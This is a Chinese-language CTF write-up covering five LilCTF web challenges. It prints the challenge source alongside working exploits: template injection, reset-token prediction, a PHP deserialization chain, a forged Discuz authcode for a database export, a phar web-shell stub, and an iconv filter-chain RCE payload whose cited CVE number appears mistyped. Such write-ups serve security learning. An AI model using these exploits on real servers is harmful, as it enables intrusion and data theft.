---
title: lilctf
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/08/24/lilctf
published_at: '2025-08-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- web
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:724cc1c6c96fced21ec4634f56fce8e54b13fa87bd912c15b993dc6996ad2a5b
---

> **原文标题**：lilctf
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/08/24/lilctf>
> **发布日期**：2025-08-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

水一篇

## **ez_bottle**

源码

```python
from bottle import route, run, template, post, request, static_file, error
import os
import zipfile
import hashlib
import time

# hint: flag in /flag , have a try

UPLOAD_DIR = os.path.join(os.path.dirname(__file__), 'uploads')
os.makedirs(UPLOAD_DIR, exist_ok=True)

STATIC_DIR = os.path.join(os.path.dirname(__file__), 'static')
MAX_FILE_SIZE = 1 * 1024 * 1024

BLACK_DICT = ["{", "}", "os", "eval", "exec", "sock", "<", ">", "bul", "class", "?", ":", "bash", "_", "globals",
              "get", "open"]

def contains_blacklist(content):
    return any(black in content for black in BLACK_DICT)

def is_symlink(zipinfo):
    return (zipinfo.external_attr >> 16) & 0o170000 == 0o120000

def is_safe_path(base_dir, target_path):
    return os.path.realpath(target_path).startswith(os.path.realpath(base_dir))

@route('/')
def index():
    return static_file('index.html', root=STATIC_DIR)

@route('/static/<filename>')
def server_static(filename):
    return static_file(filename, root=STATIC_DIR)

@route('/upload')
def upload_page():
    return static_file('upload.html', root=STATIC_DIR)

@post('/upload')
def upload():
    zip_file = request.files.get('file')
    if not zip_file or not zip_file.filename.endswith('.zip'):
        return 'Invalid file. Please upload a ZIP file.'

    if len(zip_file.file.read()) > MAX_FILE_SIZE:
        return 'File size exceeds 1MB. Please upload a smaller ZIP file.'

    zip_file.file.seek(0)

    current_time = str(time.time())
    unique_string = zip_file.filename + current_time
    md5_hash = hashlib.md5(unique_string.encode()).hexdigest()
    extract_dir = os.path.join(UPLOAD_DIR, md5_hash)
    os.makedirs(extract_dir)

    zip_path = os.path.join(extract_dir, 'upload.zip')
    zip_file.save(zip_path)

    try:
        with zipfile.ZipFile(zip_path, 'r') as z:
            for file_info in z.infolist():
                if is_symlink(file_info):
                    return 'Symbolic links are not allowed.'

                real_dest_path = os.path.realpath(os.path.join(extract_dir, file_info.filename))
                if not is_safe_path(extract_dir, real_dest_path):
                    return 'Path traversal detected.'

            z.extractall(extract_dir)
    except zipfile.BadZipFile:
        return 'Invalid ZIP file.'

    files = os.listdir(extract_dir)
    files.remove('upload.zip')

    return template("文件列表: {{files}}\n访问: /view/{{md5}}/{{first_file}}",
                    files=", ".join(files), md5=md5_hash, first_file=files[0] if files else "nofile")

@route('/view/<md5>/<filename>')
def view_file(md5, filename):
    file_path = os.path.join(UPLOAD_DIR, md5, filename)
    if not os.path.exists(file_path):
        return "File not found."

    with open(file_path, 'r', encoding='utf-8') as f:
        content = f.read()

    if contains_blacklist(content):
        return "you are hacker!!!nonono!!!"

    try:
        return template(content)
    except Exception as e:
        return f"Error rendering template: {str(e)}"

@error(404)
def error404(error):
    return "bbbbbboooottle"

@error(403)
def error403(error):
    return "Forbidden: You don't have permission to access this resource."

if __name__ == '__main__':
    run(host='0.0.0.0', port=5000, debug=False)
```

可以渲染我们上传的文件，加了点waf。

先在本地测试，发现可以执行单行python代码，并且`@route('/static/<filename>')`路由可以直接读取文件，直接读flag，然后写入就好。

```python
% 𝔬pen('static/film', 'w').write(𝔬pen('/flag', 'r').read())
```

![image-20250815170839491](./images/01.webp)

## **Ekko_note**

```python
# -*- encoding: utf-8 -*-
'''
@File    :   app.py
@Time    :   2066/07/05 19:20:29
@Author  :   Ekko exec inc. 某牛马程序员
'''
import os
import time
import uuid
import requests

from functools import wraps
from datetime import datetime
from secrets import token_urlsafe
from flask_sqlalchemy import SQLAlchemy
from werkzeug.security import generate_password_hash, check_password_hash
from flask import Flask, render_template, redirect, url_for, request, flash, session

SERVER_START_TIME = time.time()

# 欸我艹这两行代码测试用的忘记删了，欸算了都发布了，我们都在用力地活着，跟我的下班说去吧。
# 反正整个程序没有一个地方用到random库。应该没有什么问题。
import random
random.seed(SERVER_START_TIME)

admin_super_strong_password = token_urlsafe()
app = Flask(__name__)
app.config['SECRET_KEY'] = 'your-secret-key-here'
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///site.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False

db = SQLAlchemy(app)

class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(20), unique=True, nullable=False)
    email = db.Column(db.String(120), unique=True, nullable=False)
    password = db.Column(db.String(60), nullable=False)
    is_admin = db.Column(db.Boolean, default=False)
    time_api = db.Column(db.String(200), default='https://api.uuni.cn//api/time')

class PasswordResetToken(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey('user.id'), nullable=False)
    token = db.Column(db.String(36), unique=True, nullable=False)
    used = db.Column(db.Boolean, default=False)

def padding(input_string):
    byte_string = input_string.encode('utf-8')
    if len(byte_string) > 6: byte_string = byte_string[:6]
    padded_byte_string = byte_string.ljust(6, b'\x00')
    padded_int = int.from_bytes(padded_byte_string, byteorder='big')
    return padded_int

with app.app_context():
    db.create_all()
    if not User.query.filter_by(username='admin').first():
        admin = User(
            username='admin',
            email='[email protected]',
            password=generate_password_hash(admin_super_strong_password),
            is_admin=True
        )
        db.session.add(admin)
        db.session.commit()

def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user_id' not in session:
            flash('请登录', 'danger')
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function

def admin_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user_id' not in session:
            flash('请登录', 'danger')
            return redirect(url_for('login'))
        user = User.query.get(session['user_id'])
        if not user.is_admin:
            flash('你不是admin', 'danger')
            return redirect(url_for('home'))
        return f(*args, **kwargs)
    return decorated_function

def check_time_api():
    user = User.query.get(session['user_id'])
    try:
        response = requests.get(user.time_api)
        data = response.json()
        datetime_str = data.get('date')
        if datetime_str:
            print(datetime_str)
            current_time = datetime.fromisoformat(datetime_str)
            return current_time.year >= 2066
    except Exception as e:
        return None
    return None
@app.route('/')
def home():
    return render_template('home.html')

@app.route('/server_info')
@login_required
def server_info():
    return {
        'server_start_time': SERVER_START_TIME,
        'current_time': time.time()
    }
@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        username = request.form.get('username')
        email = request.form.get('email')
        password = request.form.get('password')
        confirm_password = request.form.get('confirm_password')

        if password != confirm_password:
            flash('密码错误', 'danger')
            return redirect(url_for('register'))

        existing_user = User.query.filter_by(username=username).first()
        if existing_user:
            flash('已经存在这个用户了', 'danger')
            return redirect(url_for('register'))

        existing_email = User.query.filter_by(email=email).first()
        if existing_email:
            flash('这个邮箱已经被注册了', 'danger')
            return redirect(url_for('register'))

        hashed_password = generate_password_hash(password)
        new_user = User(username=username, email=email, password=hashed_password)
        db.session.add(new_user)
        db.session.commit()

        flash('注册成功，请登录', 'success')
        return redirect(url_for('login'))

    return render_template('register.html')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')

        user = User.query.filter_by(username=username).first()
        if user and check_password_hash(user.password, password):
            session['user_id'] = user.id
            session['username'] = user.username
            session['is_admin'] = user.is_admin
            flash('登陆成功，欢迎!', 'success')
            return redirect(url_for('dashboard'))
        else:
            flash('用户名或密码错误!', 'danger')
            return redirect(url_for('login'))

    return render_template('login.html')

@app.route('/logout')
@login_required
def logout():
    session.clear()
    flash('成功登出', 'info')
    return redirect(url_for('home'))

@app.route('/dashboard')
@login_required
def dashboard():
    return render_template('dashboard.html')

@app.route('/forgot_password', methods=['GET', 'POST'])
def forgot_password():
    if request.method == 'POST':
        email = request.form.get('email')
        user = User.query.filter_by(email=email).first()
        if user:
            # 选哪个UUID版本好呢，好头疼 >_<
            # UUID v8吧，看起来版本比较新
            token = str(uuid.uuid8(a=padding(user.username))) # 可以自定义参数吗原来，那把username放进去吧
            reset_token = PasswordResetToken(user_id=user.id, token=token)
            db.session.add(reset_token)
            db.session.commit()
            # TODO：写一个SMTP服务把token发出去
            flash(f'密码恢复token已经发送，请检查你的邮箱', 'info')
            return redirect(url_for('reset_password'))
        else:
            flash('没有找到该邮箱对应的注册账户', 'danger')
            return redirect(url_for('forgot_password'))

    return render_template('forgot_password.html')

@app.route('/reset_password', methods=['GET', 'POST'])
def reset_password():
    if request.method == 'POST':
        token = request.form.get('token')
        new_password = request.form.get('new_password')
        confirm_password = request.form.get('confirm_password')

        if new_password != confirm_password:
            flash('密码不匹配', 'danger')
            return redirect(url_for('reset_password'))

        reset_token = PasswordResetToken.query.filter_by(token=token, used=False).first()
        if reset_token:
            user = User.query.get(reset_token.user_id)
            user.password = generate_password_hash(new_password)
            reset_token.used = True
            db.session.commit()
            flash('成功重置密码！请重新登录', 'success')
            return redirect(url_for('login'))
        else:
            flash('无效或过期的token', 'danger')
            return redirect(url_for('reset_password'))

    return render_template('reset_password.html')

@app.route('/execute_command', methods=['GET', 'POST'])
@login_required
def execute_command():
    result = check_time_api()
    if result is None:
        flash("API死了啦，都你害的啦。", "danger")
        return redirect(url_for('dashboard'))

    if not result:
        flash('2066年才完工哈，你可以穿越到2066年看看', 'danger')
        return redirect(url_for('dashboard'))

    if request.method == 'POST':
        command = request.form.get('command')
        os.system(command) # 什么？你说安全？不是，都说了还没完工催什么。
        return redirect(url_for('execute_command'))

    return render_template('execute_command.html')

@app.route('/admin/settings', methods=['GET', 'POST'])
@admin_required
def admin_settings():
    user = User.query.get(session['user_id'])

    if request.method == 'POST':
        new_api = request.form.get('time_api')
        user.time_api = new_api
        db.session.commit()
        flash('成功更新API！', 'success')
        return redirect(url_for('admin_settings'))

    return render_template('admin_settings.html', time_api=user.time_api)

if __name__ == '__main__':
    app.run(debug=False, host="0.0.0.0")
```

我们先简单看一下代码，就知道要先拿到admin，再改time_api过时间校验就可以rce了。

### uuid

server_info可以直接看server_start_time，也就是随机数种子，利用这个算一下token就可以了

```python
import random
import uuid

seed=1755267676.249836
random.seed(seed)

# ==================== Flask 内部逻辑一致的函数 ====================
def padding(input_string):
    byte_string = input_string.encode('utf-8')
    if len(byte_string) > 6: byte_string = byte_string[:6]
    padded_byte_string = byte_string.ljust(6, b'\x00')
    padded_int = int.from_bytes(padded_byte_string, byteorder='big')
    return padded_int

_RFC_4122_VERSION_8_FLAGS = (8 << 76)

print(uuid.uuid8(a=padding('admin')))
```

用docker拉了一个python:3.14-rc-slim的镜像，得到这个uuid。

![image-20250815225549255](./images/02.webp)

![image-20250815225429258](./images/03.webp)

### api

然后在VPS上开一个返回时间的服务

```python
from flask import Flask, jsonify
from datetime import datetime

app = Flask(__name__)

@app.route("/", methods=["GET"])
def get_time():
    # 固定返回 2066 年之后的时间，格式为 YYYY-MM-DD HH:MM:SS
    future_time = datetime(2067, 1, 1, 0, 0, 0).strftime("%Y-%m-%d %H:%M:%S")
    return jsonify({"date": future_time})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8888)
```

现在就可以rce了

![image-20250815231313953](./images/04.webp)

感觉题目设计有问题，不应该给server_start_time的，设计成要计算token的话更合理一点。

## **Your Uns3r**

```php
<?php
highlight_file(__FILE__);
class User
{
    public $username;
    public $value;
    public function exec()
    {
        $ser = unserialize(serialize(unserialize($this->value)));
        if ($ser != $this->value && $ser instanceof Access) {
            include($ser->getToken());
        }
    }
    public function __destruct()
    {
        if ($this->username == "admin") {
            $this->exec();
        }
    }
}

class Access
{
    protected $prefix;
    protected $suffix;

    public function getToken()
    {
        if (!is_string($this->prefix) || !is_string($this->suffix)) {
            throw new Exception("Go to HELL!");
        }
        $result = $this->prefix . 'lilctf' . $this->suffix;
        if (strpos($result, 'pearcmd') !== false) {
            throw new Exception("Can I have peachcmd?");
        }
        return $result;

    }
}

$ser = $_POST["user"];
if (strpos($ser, 'admin') !== false && strpos($ser, 'Access":') !== false) {
    exit ("no way!!!!");
}

$user = unserialize($ser);
throw new Exception("nonono!!!");
```

先生成value的序列化字符串

```php
<?php

class Access{
    #protected $prefix='php://filter/';
    #protected $suffix='/convert.base64-encode/resource=/flag';

    protected $prefix='film/';
    protected $suffix='/../../../../../var/log/nginx/access.log';

}

$access = new Access();
$tmp= serialize($access);
$tmp = str_replace("\0", '^', $tmp);

echo $tmp;
```

再生成exp

```php
<?php

class User
{
    public $username;
    public $value;
}

class Access
{
    protected $prefix;
    protected $suffix;

}

$a=new User();
$a->value='O:6:"Access":2:{s:9:"^*^prefix";s:5:"film/";s:9:"^*^suffix";s:40:"/../../../../../var/log/nginx/access.log";}';
$a->username=0;
$exp=serialize($a);
$exp = substr(str_replace('^', '%00', $exp), 0, -1);

echo $exp;
```

可以日志包含，或者直接伪协议。整个题的原理看我exp怎么写的就知道为什么了。

![image-20250817003741359](./images/05.webp)

## **我曾有一份工作**

> 一次备份，换来的是一张辞职信
>
> flag 在 `pre_a_flag` 表里
>
> 本题允许使用扫描器

题目说了可以用扫描器，其实能猜到有备份文件泄露了。扫到了，解压后可以看到里面就是源码

![image-20250817004933256](./images/06.webp)

flag在数据库里面，并且题目说到了备份问题，有可以在api目录下面db/dbbak.php找到备份操作。所有可以想到很有可能是通过备份数据库来拿到flag。先看看dbbak.php的内容

的确有导出操作

![image-20250824193105201](./images/07.webp)

但是这里的method是由`parse_str(_authcode($code, 'DECODE', UC_KEY), $get);`决定的。所以我们再看看如何使用

有这两个参数

```php
$code = @$_GET['code'];
$apptype = @$_GET['apptype'];
```

可以传入code和apptype，这里的apptype估计是api是多个框架使用的，所以会进行选择。我们传discuzx就好了。然后就是code，它就是用来给get赋值。

接下来找到具体逻辑

```php
function _authcode($string, $operation = 'DECODE', $key = '', $expiry = 0) {
    $ckey_length = 4;

    $key = md5($key ? $key : UC_KEY);
    $keya = md5(substr($key, 0, 16));
    $keyb = md5(substr($key, 16, 16));
    $keyc = $ckey_length ? ($operation == 'DECODE' ? substr($string, 0, $ckey_length): substr(md5(microtime()), -$ckey_length)) : '';

    $cryptkey = $keya.md5($keya.$keyc);
    $key_length = strlen($cryptkey);

    $string = $operation == 'DECODE' ? base64_decode(substr($string, $ckey_length)) : sprintf('%010d', $expiry ? $expiry + time() : 0).substr(md5($string.$keyb), 0, 16).$string;
    $string_length = strlen($string);

    $result = '';
    $box = range(0, 255);

    $rndkey = array();
    for($i = 0; $i <= 255; $i++) {
        $rndkey[$i] = ord($cryptkey[$i % $key_length]);
    }

    for($j = $i = 0; $i < 256; $i++) {
        $j = ($j + $box[$i] + $rndkey[$i]) % 256;
        $tmp = $box[$i];
        $box[$i] = $box[$j];
        $box[$j] = $tmp;
    }

    for($a = $j = $i = 0; $i < $string_length; $i++) {
        $a = ($a + 1) % 256;
        $j = ($j + $box[$a]) % 256;
        $tmp = $box[$a];
        $box[$a] = $box[$j];
        $box[$j] = $tmp;
        $result .= chr(ord($string[$i]) ^ ($box[($box[$a] + $box[$j]) % 256]));
    }

    if($operation == 'DECODE') {
        if(((int)substr($result, 0, 10) == 0 || (int)substr($result, 0, 10) - time() > 0) && substr($result, 10, 16) === substr(md5(substr($result, 26).$keyb), 0, 16)) {
            return substr($result, 26);
        } else {
                return '';
            }
    } else {
        return $keyc.str_replace('=', '', base64_encode($result));
    }

}
```

把这个逻辑扣下来生成一个code，UC_KEY在config_ucenter.php里面。(_authcode里面的UC_KEY也要改成$UC_KEY，要不然虽然能生成，但是结果过不了验证

```php
<?php
function _authcode($string, $operation = 'DECODE', $key = '', $expiry = 0) {......}

$UC_KEY='N8ear1n0q4s646UeZeod130eLdlbqfs1BbRd447eq866gaUdmek7v2D9r9EeS6vb';

$code = _authcode('method=export'.'&time='.time(), 'ENCODE', $UC_KEY);
echo $code."\n";

parse_str(_authcode($code, 'DECODE', $UC_KEY), $get);
var_dump($get);
```

![image-20250824210235539](./images/08.webp)

![image-20250824210141772](./images/09.webp)

下载sql文件，里面有两个插入操作

```
INSERT INTO pre_a_flag VALUES ('1',0x666c61677b746573745f666c61677d);
INSERT INTO pre_a_flag VALUES ('2',0x4c494c4354467b39323931383837302d326133612d343166322d613462632d3966313037366235393138317d);
```

转16进制得到`LILCTF{92918870-2a3a-41f2-a4bc-9f1076b59181}`

## **php_jail_is_my_cry**

```php
<?php
if (isset($_POST['url'])) {
    $url = $_POST['url'];
    $file_name = basename($url);

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $data = curl_exec($ch);
    curl_close($ch);

    if ($data) {
        file_put_contents('/tmp/'.$file_name, $data);
        echo "文件已下载: <a href='?down=$file_name'>$file_name</a>";
    } else {
        echo "下载失败。";
    }
}

if (isset($_GET['down'])){
    include '/tmp/' . basename($_GET['down']);
    exit;
}

// 上传文件
if (isset($_FILES['file'])) {
    $target_dir = "/tmp/";
    $target_file = $target_dir . basename($_FILES["file"]["name"]);
    $orig = $_FILES["file"]["tmp_name"];
    $ch = curl_init('file://'. $orig);

    // I hide a trick to bypass open_basedir, I'm sure you can find it.

    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $data = curl_exec($ch);
    curl_close($ch);
    if (stripos($data, '<?') === false && stripos($data, 'php') === false && stripos($data, 'halt') === false) {
        file_put_contents($target_file, $data);
    } else {
        echo "存在 `<?` 或者 `php` 或者 `halt` 恶意字符!";
        $data = null;
    }
}
?>
```

还有一行这个

open_basedir = /var/www/html:/tmp

### curl

down参数有basename，url也就是调用了down参数，所以两个都不用看了

注意到题目说`// I hide a trick to bypass open_basedir, I'm sure you can find it.`

搜一下curl和open_basedir的绕过

![image-20250819132632534](./images/10.webp)

这里说到了可以通过curl_setopt($ch, CURLOPT_PROTOCOLS_STR, “all”);这个来绕过，也就是题目隐藏的代码

接下来就是用curl读取本地文件放入tmp目录，再用down来读取文件内容。

又发现`$ch = curl_init('file://'. $orig);`,这里的参数是这样拼接的，实际上我们是不可控的。

### phar

还是利用down参数的include一个phar来实现文件读取

phar的内容就需要用到我们刚刚找到curl来绕过open_basedir了

```php
<?php
$phar = new Phar('film.phar');
$phar->startBuffering();

$stub = <<<'STUB'
<?php

    if (isset($_POST["film"])) {
        $ch = curl_init("file://". $_POST["film"]);
        curl_setopt($ch, CURLOPT_PROTOCOLS_STR, "all");
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        $data = curl_exec($ch);
        curl_close($ch);
        echo $data;
    }

    if (isset($_POST["include"])) {
        include $_POST["include"];
    }
    __HALT_COMPILER();
?>
STUB;

$phar->setStub($stub);
$phar->addFromString('test.txt', 'test');
$phar->stopBuffering();
?>
```

然后gzip打包一下就能绕过waf了。现在成功完成文件读取

![image-20250819135635724](./images/11.webp)

### CVE-2024-2491

看php.ini会发现，过滤了超多东西

![image-20250819210236314](./images/12.webp)

但是众所周知，include是禁用不了的。所以不难想到有要用CVE-2024-2491来RCE了，但是题目说了`allow_url_include`没开。那就不能用data协议。

下载到libc和maps之后，用kezibei师傅的脚本生成一个payload

![image-20250819214429606](./images/13.webp)

```
php://filter/read=zlib.inflate|zlib.inflate|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.UTF-8.ISO-2022-CN-EXT|convert.quoted-printable-decode|convert.iconv.latin1.latin1/resource=data:text/plain;base64,e3t3Y98TFwG2B32vM28Zz4vMf/Dg3TezZ6I6GfvZOFX2yFtyvnfcOpulY4JYZ3D9fK/6nel7jb+FZAdd52LACw6ITHvasfruurDjq+4lrd96RncSLxN+HQadqZaPsravvrpx1fYb2brF3SnN+DUw+CRF9u249TardM0r3W9Rp+8o3VQgYMXU35uOXn119VXE1VvzGe6/Dvtv8+PDry1vS2/uv1Zb/Sa//+/Tv/t/LfDM2nvp+09H0ZPnmQm44H/5eam9ttsuHsu6m1S/8vfn1Prqd7e37bf9Nv373mtx8ze9+3370/frv3++/29jPylfEr9h/6b+5r/OfOK9fQy/wv56+7D712/Ev/v9+fS/mi9VK3+vffc9dX/9O/bz539//vrr9fR9e/a+/X79dcJd+a3Xf+1a/3q++v1736ff/mp3+l/M9+effx1fav9kz/7n11+31Px9+2vK9/1zDOYVrJvyazrQW9IE4s5kWmr36qugmDA9dabu/9PlHtvYCYTE4UqXY7MuRvXrnlJRmmk/qnhU8ahiOis+8GVaVPKy27HH7u7r2+bSmSJNqPjMX2matutu6p23rzO8p3hsY6Sy8dkro2PWHttecrN/zx0N+Ue7P90+v/9fhJfLDT4COi9HvRILX/1RN/bbYrefCYKJ1sTbJPW02fWIPAA=
```

然后把后面的base64内容，直接上传到tmp目录

再加一个convert.base64-decode过滤器触发一下

```
php://filter/read=convert.base64-decode|zlib.inflate|zlib.inflate|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.latin1.latin1|dechunk|convert.iconv.UTF-8.ISO-2022-CN-EXT|convert.quoted-printable-decode|convert.iconv.latin1.latin1/resource=
```

出502就大概是成功了（我的这个phar后面加了一个include功能）

![image-20250819214400262](./images/14.webp)

读取flag

![image-20250819214510172](./images/15.webp)
